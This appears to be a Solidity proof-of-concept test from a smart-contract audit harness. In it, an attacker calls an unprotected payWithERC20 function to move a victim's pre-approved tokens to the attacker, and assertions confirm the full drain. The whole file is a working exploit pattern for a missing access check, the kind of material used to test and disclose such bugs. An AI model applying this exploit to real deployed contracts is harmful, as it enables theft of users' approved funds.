// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);

        // Normal setup: victim holds tokens and approves the protocol so fees can be charged
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 attackerBefore = mockToken.balanceOf(attacker);
        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker directly calls the unprotected payWithERC20, redirecting victim's
        // approved tokens to an arbitrary recipient (self). No owner action required.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - attackerBefore, 1000e18, "attacker did not drain victim");
        assertEq(victimBefore - mockToken.balanceOf(victim), 1000e18, "victim not drained");
    }
}
